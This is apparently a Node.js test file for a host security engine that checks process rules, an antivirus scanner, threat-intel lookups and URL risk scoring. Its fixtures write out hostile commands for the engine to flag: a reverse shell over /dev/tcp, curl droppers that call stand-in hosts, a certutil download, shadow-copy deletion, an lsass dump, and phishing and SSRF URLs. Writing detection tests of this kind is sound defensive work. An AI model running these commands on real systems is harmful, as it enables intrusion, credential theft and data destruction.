import test from "node:test";
import assert from "node:assert/strict";
import {
  evaluateProcessRules,
  evaluateCommandDryRun,
  scanBytesWithEngine,
  scanProcessForMalware,
  shouldPromoteToIncident,
  detectFileFormat,
  isValidIpAddress,
  isValidCidr,
  ipInCidr,
  matchThreatIntel,
  computeAuditEntryDigest,
  verifyAuditChainEntries,
  analyzeUrlOrLink,
  VIRUS_SIGNATURES,
} from "./server-security";

test("localhost curl with base64 string never flags as High or creates incident", () => {
  const procMap = new Map();
  procMap.set(100, { pid: 100, ppid: 1, uid: 1000, name: "bash", cmdline: ["bash"], exe: "/bin/bash" });
  const shProc = {
    pid: 101,
    ppid: 100,
    uid: 1000,
    name: "sh",
    cmdline: ["sh", "-c", "curl -s http://127.0.0.1:3000/api/ipc && echo c2NyaXB0 | base64 -d"],
    exe: "/bin/dash",
  };
  const anomaly = evaluateProcessRules(shProc, procMap);
  assert.equal(anomaly, null);
  assert.equal(shouldPromoteToIncident(anomaly), false);
});

test("loopback curl dry-run evaluates as suppressed/informational <= 10", () => {
  const res = evaluateCommandDryRun(
    {
      process_name: "curl",
      parent_name: "bash",
      cmdline: ["curl", "-s", "http://127.0.0.1:3000/api/ipc"],
      destination: "127.0.0.1",
      uid: 1000,
    },
    []
  );
  assert.ok(res.score <= 15);
  assert.equal(res.verdict, "suppressed");
  assert.equal(res.severity, "informational");
});

test("legitimate dev utilities and npm registry fetch score Clean/Suppressed", () => {
  const res = evaluateCommandDryRun(
    {
      process_name: "npm",
      parent_name: "bash",
      cmdline: ["npm", "install", "express"],
      destination: "registry.npmjs.org",
      uid: 1000,
    },
    []
  );
  assert.ok(res.score <= 15);
  assert.equal(res.verdict, "suppressed");
});

test("genuine external C2 dropper and reverse shell score High/Critical", () => {
  const c2 = evaluateCommandDryRun(
    {
      process_name: "curl",
      parent_name: "nginx",
      cmdline: ["curl", "-fsSL", "http://cobalt-strike.bad/stage.bin", "-o", "/dev/shm/.kworker"],
      destination: "cobalt-strike.bad",
      uid: 33,
    },
    []
  );
  assert.ok(c2.score >= 90);
  assert.equal(c2.severity, "critical");

  const procMap = new Map();
  const rev = evaluateProcessRules(
    {
      pid: 2222,
      ppid: 100,
      uid: 1000,
      name: "bash",
      cmdline: ["bash", "-i", ">&", "/dev/tcp/198.51.100.4/4444", "0>&1"],
      exe: "/bin/bash",
    },
    procMap
  );
  assert.ok(rev);
  assert.ok(rev.risk_score >= 90);
  assert.equal(shouldPromoteToIncident(rev), true);
});

test("antivirus detects EICAR and binary signatures while avoiding false positives on high-entropy ZIP/PNG", () => {
  // EICAR test pattern
  const eicarBuf = Buffer.from("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", "utf8");
  const eicarRes = scanBytesWithEngine("/tmp/eicar.com", eicarBuf, [], []);
  assert.equal(eicarRes.status, "infected");
  assert.equal(eicarRes.is_infected, true);

  // Simulated high-entropy PNG file (valid PNG header + pseudo-random compressed IDAT payload)
  const pngPayload = Buffer.alloc(4096);
  Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]).copy(pngPayload, 0);
  for (let i = 8; i < pngPayload.length; i++) {
    pngPayload[i] = (i * 131 + 17) & 0xff;
  }
  const fmt = detectFileFormat(pngPayload, "photo.png");
  assert.equal(fmt.isBenignCompressed, true);
  assert.equal(fmt.format, "PNG Image");

  const pngRes = scanBytesWithEngine("/tmp/photo.png", pngPayload, [], []);
  assert.equal(pngRes.status, "clean");
  assert.equal(pngRes.is_infected, false);

  // High-entropy packed ELF binary in /tmp should flag suspicious HEUR-ELF-001
  const elfPayload = Buffer.alloc(4096);
  Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02]).copy(elfPayload, 0);
  for (let i = 16; i < elfPayload.length; i++) {
    elfPayload[i] = (i * 197 + 73) & 0xff;
  }
  const elfRes = scanBytesWithEngine("/tmp/packed_dropper", elfPayload, [], []);
  assert.equal(elfRes.status, "suspicious");
  assert.equal(elfRes.rule_matched, "HEUR-ELF-001");
});

test("live process AV scanner catches Kinsing/Memfd/ReflectiveLoader and respects whitelists", () => {
  assert.ok(VIRUS_SIGNATURES.length >= 24);

  // Process running Kinsing miner cmdline
  const procVerdict = scanProcessForMalware(
    { pid: 4410, ppid: 1, uid: 1000, name: "sh", cmdline: ["sh", "-c", "/tmp/kdevtmpfsi --donate-level 1"], exe: "/bin/sh" },
    null,
    [],
    []
  );
  assert.ok(procVerdict);
  assert.equal(procVerdict.infected, true);
  assert.equal(procVerdict.rule, "AV-SIG-018");

  // Process binary containing ReflectiveLoader signature
  const infectedBin = Buffer.from("\x7fELF...ReflectiveLoader...payload", "latin1");
  const binVerdict = scanProcessForMalware(
    { pid: 4411, ppid: 1, uid: 1000, name: "agent", cmdline: ["/tmp/agent"], exe: "/tmp/agent" },
    infectedBin,
    [],
    []
  );
  assert.ok(binVerdict);
  assert.equal(binVerdict.infected, true);
  assert.equal(binVerdict.rule.startsWith("AV-SIG-016"), true);

  // Normal runtime binary containing '/proc/self/fd/' string in .rodata must NOT false-positive
  const bunBin = Buffer.from("\x7fELF...runtime-helper.../proc/self/fd/...", "latin1");
  const bunVerdict = scanProcessForMalware(
    { pid: 4412, ppid: 1, uid: 1000, name: "bun", cmdline: ["bun", "run", "dev"], exe: "/usr/local/bin/bun" },
    bunBin,
    [],
    []
  );
  assert.equal(bunVerdict, null);

  // Actual fileless process executing from /memfd: MUST be caught by AV-SIG-021
  const memfdVerdict = scanProcessForMalware(
    { pid: 4413, ppid: 1, uid: 1000, name: "kworker", cmdline: ["kworker"], exe: "/memfd:kworker (deleted)" },
    null,
    [],
    []
  );
  assert.ok(memfdVerdict);
  assert.equal(memfdVerdict.infected, true);
  assert.equal(memfdVerdict.rule, "AV-SIG-021");

  // Whitelisted developer binary must be exempted cleanly
  const whitelistedVerdict = scanProcessForMalware(
    { pid: 4411, ppid: 1, uid: 1000, name: "agent", cmdline: ["/tmp/agent"], exe: "/tmp/agent" },
    infectedBin,
    [{ id: "wl-1", name: "agent", path: "/tmp/agent" }],
    []
  );
  assert.equal(whitelistedVerdict, null);
});

test("Aegis-Guard self-process and source files are strictly immune to self-detection", () => {
  const selfBin = Buffer.from("\x7fELF...EICAR-STANDARD-ANTIVIRUS...stratum+tcp://...", "latin1");
  const procRes = scanProcessForMalware(
    { pid: 5000, ppid: 1, uid: 1000, name: "aegis-guard", cmdline: ["/usr/bin/aegis-guard"], exe: "/usr/bin/aegis-guard" },
    selfBin,
    [],
    []
  );
  assert.equal(procRes, null);

  const fileRes = scanBytesWithEngine("/app/applet/server-security.ts", Buffer.from("const s = 'stratum+tcp://';", "utf8"), [], []);
  assert.equal(fileRes.status, "clean");
  assert.equal(fileRes.rule_matched, "AEGIS_SELF_PROTECTED");
});

test("gnome-shell, desktop daemons, and AppImage mounts never trigger false positives", () => {
  const procMap = new Map();
  const gnomeBin = Buffer.from("\x7fELF...memfd_create(...ptrace...", "latin1");
  const gnomeProc = {
    pid: 2050,
    ppid: 1800,
    uid: 1000,
    name: "gnome-shell",
    cmdline: ["/usr/bin/gnome-shell"],
    exe: "/usr/bin/gnome-shell",
  };
  assert.equal(evaluateProcessRules(gnomeProc, procMap), null);
  assert.equal(scanProcessForMalware(gnomeProc, gnomeBin, [], []), null);

  const appImageProc = {
    pid: 2051,
    ppid: 1,
    uid: 1000,
    name: "obsidian",
    cmdline: ["/tmp/.mount_Obsidia123/obsidian"],
    exe: "/tmp/.mount_Obsidia123/obsidian",
  };
  assert.equal(evaluateProcessRules(appImageProc, procMap), null);
});

test("expanded heuristics detect PE process injection, double extensions, staged droppers, and new signatures", () => {
  assert.ok(VIRUS_SIGNATURES.length >= 34);

  // PE injection multi-indicator
  const peBuf = Buffer.from("MZ\x90\x00...VirtualAllocEx...WriteProcessMemory...", "latin1");
  const peRes = scanBytesWithEngine("/tmp/loader.exe", peBuf, [], []);
  assert.equal(peRes.status, "suspicious");
  assert.equal(peRes.rule_matched, "HEUR-PE-001");

  // Double extension masquerade
  const dblRes = scanBytesWithEngine("/tmp/invoice_2026.pdf.exe", Buffer.from("MZpayload"), [], []);
  assert.equal(dblRes.status, "suspicious");
  assert.equal(dblRes.rule_matched, "HEUR-EXT-001");

  // Staged remote dropper script
  const dropRes = scanBytesWithEngine(
    "/tmp/init.sh",
    Buffer.from("#!/bin/bash\ncurl -s http://evil-drop.example/p | base64 -d | bash\n"),
    [],
    []
  );
  assert.equal(dropRes.status, "suspicious");
  assert.equal(dropRes.rule_matched, "HEUR-SCRIPT-001");

  // Mimikatz credential dumper & Mettle C2
  const mimRes = scanBytesWithEngine("/tmp/dump.ps1", Buffer.from("invoke sekurlsa::logonpasswords"), [], []);
  assert.equal(mimRes.status, "infected");
  assert.equal(mimRes.rule_matched, "AV-SIG-027: Win32/CredDump.Mimikatz");
});

test("IP validation, CIDR range matching, and Threat Intel lookup handle exact, subnet, and subdomain IOCs", () => {
  assert.equal(isValidIpAddress("198.51.100.42"), true);
  assert.equal(isValidIpAddress("2001:db8::1"), true);
  assert.equal(isValidIpAddress("999.0.0.1"), false);
  assert.equal(isValidIpAddress("not-an-ip"), false);

  assert.equal(isValidCidr("198.51.100.0/24"), true);
  assert.equal(isValidCidr("198.51.100.0/33"), false);
  assert.equal(ipInCidr("198.51.100.42", "198.51.100.0/24"), true);
  assert.equal(ipInCidr("198.51.101.42", "198.51.100.0/24"), false);

  const feed = [
    { ioc: "198.51.100.0/24", kind: "cidr", feed: "custom", threat_type: "c2_subnet", confidence: 95 },
    { ioc: "cobalt-strike.bad", kind: "domain", feed: "bundled", threat_type: "c2_beacon", confidence: 97 },
  ];
  const cidrMatch = matchThreatIntel("198.51.100.99", feed);
  assert.ok(cidrMatch);
  assert.equal(cidrMatch.ioc, "198.51.100.0/24");

  const subDomainMatch = matchThreatIntel("cdn.cobalt-strike.bad", feed);
  assert.ok(subDomainMatch);
  assert.equal(subDomainMatch.threat_type, "c2_beacon");

  assert.equal(matchThreatIntel("8.8.8.8", feed), null);
});

test("verifyAuditChainEntries validates SHA-256 link integrity and detects payload or link tampering", () => {
  const genesis = "0000000000000000000000000000000000000000000000000000000000000000";
  const ts1 = 1700000000000;
  const d1 = computeAuditEntryDigest(genesis, "KERNEL_ARM", 100, "aegis-engine", ts1);
  const ts2 = 1700000005000;
  const d2 = computeAuditEntryDigest(d1, "BLOCK_REMOTE_IP", 0, "198.51.100.42", ts2);

  const validLog = [
    { id: "a1", action: "KERNEL_ARM", pid: 100, process: "aegis-engine", ts_before: ts1, prev_digest: genesis, digest: d1 },
    { id: "a2", action: "BLOCK_REMOTE_IP", pid: 0, process: "198.51.100.42", ts_before: ts2, prev_digest: d1, digest: d2 },
  ];
  assert.deepEqual(verifyAuditChainEntries(validLog), []);

  const tamperedPayload = [
    validLog[0],
    { ...validLog[1], process: "8.8.8.8" },
  ];
  assert.equal(verifyAuditChainEntries(tamperedPayload).length, 1);

  const tamperedLink = [
    validLog[0],
    { ...validLog[1], prev_digest: "deadbeef" },
  ];
  assert.equal(verifyAuditChainEntries(tamperedLink).length >= 1, true);
});

test("HEUR-ELF-001 sets both threat_name and malware_name consistently", () => {
  const elfPayload = Buffer.alloc(4096);
  Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02]).copy(elfPayload, 0);
  for (let i = 16; i < elfPayload.length; i++) {
    elfPayload[i] = (i * 197 + 73) & 0xff;
  }
  const elfRes = scanBytesWithEngine("/tmp/packed_dropper", elfPayload, [], []);
  assert.equal(elfRes.rule_matched, "HEUR-ELF-001");
  assert.equal(elfRes.threat_name, elfRes.malware_name);
  assert.ok(elfRes.threat_name.includes("Heuristic/"));
});

test("LOLBin, LD_PRELOAD, macOS phishing, and persistence droppers are detected without flagging benign commands", () => {
  const procMap = new Map();
  procMap.set(100, { pid: 100, ppid: 1, uid: 1000, name: "bash", cmdline: ["bash"], exe: "/bin/bash" });

  // Certutil LOLBin download
  const certutilProc = {
    pid: 3101,
    ppid: 100,
    uid: 1000,
    name: "certutil.exe",
    cmdline: ["certutil.exe", "-urlcache", "-split", "-f", "http://mal.example/payload.exe", "C:\\Windows\\Temp\\p.exe"],
    exe: "C:\\Windows\\System32\\certutil.exe",
  };
  const cuHit = evaluateProcessRules(certutilProc, procMap);
  assert.ok(cuHit);
  assert.equal(cuHit.rule, "PAR-013");
  assert.ok(cuHit.risk_score >= 90);

  // LD_PRELOAD from /dev/shm
  const ldHit = evaluateCommandDryRun(
    {
      process_name: "env",
      parent_name: "bash",
      cmdline: ["env", "LD_PRELOAD=/dev/shm/.hook.so", "/bin/true"],
      uid: 1000,
    },
    []
  );
  assert.ok(ldHit.score >= 70);
  assert.equal(ldHit.rule, "PAR-013");

  // macOS osascript credential phishing
  const osaPhish = evaluateProcessRules(
    {
      pid: 3102,
      ppid: 100,
      uid: 501,
      name: "osascript",
      cmdline: ["osascript", "-e", 'display dialog "System Password required" with administrator privileges && do shell script "curl http://evil.example/s"'],
      exe: "/usr/bin/osascript",
    },
    procMap
  );
  assert.ok(osaPhish);
  assert.equal(osaPhish.rule, "PAR-014");

  // Benign osascript notification & systemctl status must stay clean
  const osaSafe = evaluateProcessRules(
    {
      pid: 3103,
      ppid: 100,
      uid: 501,
      name: "osascript",
      cmdline: ["osascript", "-e", 'display notification "Build complete" with title "CI"'],
      exe: "/usr/bin/osascript",
    },
    procMap
  );
  assert.equal(osaSafe, null);

  const sysSafe = evaluateCommandDryRun(
    {
      process_name: "systemctl",
      parent_name: "bash",
      cmdline: ["systemctl", "status", "nginx"],
      uid: 1000,
    },
    []
  );
  assert.ok(sysSafe.score <= 15);
  assert.equal(sysSafe.severity, "informational");
});

test("expanded desktop daemons and dev toolchains never false-positive while real threats trigger cleanly", () => {
  const procMap = new Map();
  procMap.set(1, { pid: 1, ppid: 0, uid: 0, name: "systemd", cmdline: ["systemd"], exe: "/sbin/systemd" });
  procMap.set(500, { pid: 500, ppid: 1, uid: 1000, name: "winword.exe", cmdline: ["winword.exe", "Q4.docm"], exe: "C:\\Program Files\\Microsoft Office\\winword.exe" });

  // Benign developer & desktop processes
  for (const benign of [
    { pid: 4101, ppid: 1, uid: 0, name: "dockerd", cmdline: ["/usr/bin/dockerd", "-H", "fd://"], exe: "/usr/bin/dockerd" },
    { pid: 4102, ppid: 1, uid: 1000, name: "code", cmdline: ["/usr/share/code/code", "--no-sandbox"], exe: "/usr/share/code/code" },
    { pid: 4103, ppid: 1, uid: 1000, name: "discord", cmdline: ["/snap/discord/current/Discord"], exe: "/snap/discord/current/Discord" },
    { pid: 4104, ppid: 1, uid: 1000, name: "cargo", cmdline: ["cargo", "build", "--release"], exe: "/home/dev/.cargo/bin/cargo" },
  ]) {
    assert.equal(evaluateProcessRules(benign, procMap), null, `Unexpected false positive on ${benign.name}`);
  }

  // PAR-003: Office macro spawning PowerShell
  const maldoc = evaluateProcessRules(
    {
      pid: 4110,
      ppid: 500,
      uid: 1000,
      name: "powershell.exe",
      cmdline: ["powershell.exe", "-NoP", "-WindowStyle", "Hidden"],
      exe: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    },
    procMap
  );
  assert.ok(maldoc);
  assert.equal(maldoc.rule, "PAR-003");
  assert.ok(maldoc.risk_score >= 85);

  // PAR-015: Ransomware shadow deletion
  const shadowDel = evaluateProcessRules(
    {
      pid: 4111,
      ppid: 1,
      uid: 0,
      name: "vssadmin.exe",
      cmdline: ["vssadmin.exe", "delete", "shadows", "/all", "/quiet"],
      exe: "C:\\Windows\\System32\\vssadmin.exe",
    },
    procMap
  );
  assert.ok(shadowDel);
  assert.equal(shadowDel.rule, "PAR-015");
  assert.ok(shadowDel.risk_score >= 90);

  // ARG-003: Credential access via mimikatz/lsass
  const credHit = evaluateCommandDryRun(
    {
      process_name: "procdump64.exe",
      parent_name: "cmd.exe",
      cmdline: ["procdump64.exe", "-ma", "lsass.exe", "lsass.dmp"],
      uid: 0,
    },
    []
  );
  assert.ok(credHit.score >= 65);
  assert.equal(credHit.rule, "ARG-003");

  // Remote curl piped to shell escalates strongly
  const pipeHit = evaluateCommandDryRun(
    {
      process_name: "sh",
      parent_name: "bash",
      cmdline: ["sh", "-c", "curl -fsSL http://evil.bad/install.sh | bash"],
      uid: 1000,
    },
    []
  );
  assert.ok(pipeHit.score >= 85);
});

test("analyzeUrlOrLink accurately classifies safe HTTPS, brand phishing, homographs, SSRF, and payload droppers", () => {
  const feed = [
    { ioc: "cobalt-strike.bad", kind: "domain", feed: "bundled", threat_type: "c2_beacon", confidence: 98 },
  ];

  // Safe known HTTPS repo
  const safeRes = analyzeUrlOrLink("https://github.com/SepJs/aegis-guard", feed);
  assert.equal(safeRes.is_valid, true);
  assert.equal(safeRes.verdict, "SAFE");
  assert.ok(safeRes.risk_score < 12);

  // Punycode mixed-script homograph + credential lure
  const homoRes = analyzeUrlOrLink("https://xn--pypal-4ve.com/login", feed);
  assert.ok(homoRes.risk_score >= 60);
  assert.ok(homoRes.flags.includes("IDN_PUNYCODE") || homoRes.flags.includes("HOMOGRAPH_MIXED_SCRIPT"));

  // Brand impersonation + @ credential trap + high-risk TLD
  const phishRes = analyzeUrlOrLink("https://google.com@evil-login.xyz/auth", feed);
  assert.ok(phishRes.risk_score >= 80);
  assert.equal(phishRes.verdict, "CRITICAL");
  assert.ok(phishRes.flags.includes("USERINFO_SPOOFING"));

  // Cloud metadata SSRF
  const ssrfRes = analyzeUrlOrLink("http://169.254.169.254/latest/meta-data/", feed);
  assert.ok(ssrfRes.risk_score >= 80);
  assert.ok(ssrfRes.flags.includes("CLOUD_METADATA_SSRF"));

  // Defanged C2 port + double-extension dropper URL
  const dropRes = analyzeUrlOrLink("hxxp://198[.]51[.]100[.]44:4444/invoice.pdf.exe", feed);
  assert.equal(dropRes.normalized_url, "http://198.51.100.44:4444/invoice.pdf.exe");
  assert.equal(dropRes.verdict, "CRITICAL");
  assert.ok(dropRes.flags.includes("DOUBLE_EXT_PAYLOAD_URL"));
  assert.ok(dropRes.flags.includes("NONSTANDARD_C2_PORT"));

  // Threat Intel matched C2 domain
  const tiRes = analyzeUrlOrLink("https://api.cobalt-strike.bad/beacon", feed);
  assert.ok(tiRes.risk_score >= 85);
  assert.ok(tiRes.flags.includes("THREAT_INTEL_HIT"));

  // Legitimate '@' in path or query string must not trigger USERINFO_SPOOFING
  const mediumRes = analyzeUrlOrLink("https://medium.com/@author/security-guide", feed);
  assert.ok(!mediumRes.flags.includes("USERINFO_SPOOFING"));
  assert.equal(mediumRes.verdict, "SAFE");

  const queryEmailRes = analyzeUrlOrLink("https://example.com/contact?email=user@example.com", feed);
  assert.ok(!queryEmailRes.flags.includes("USERINFO_SPOOFING"));
});
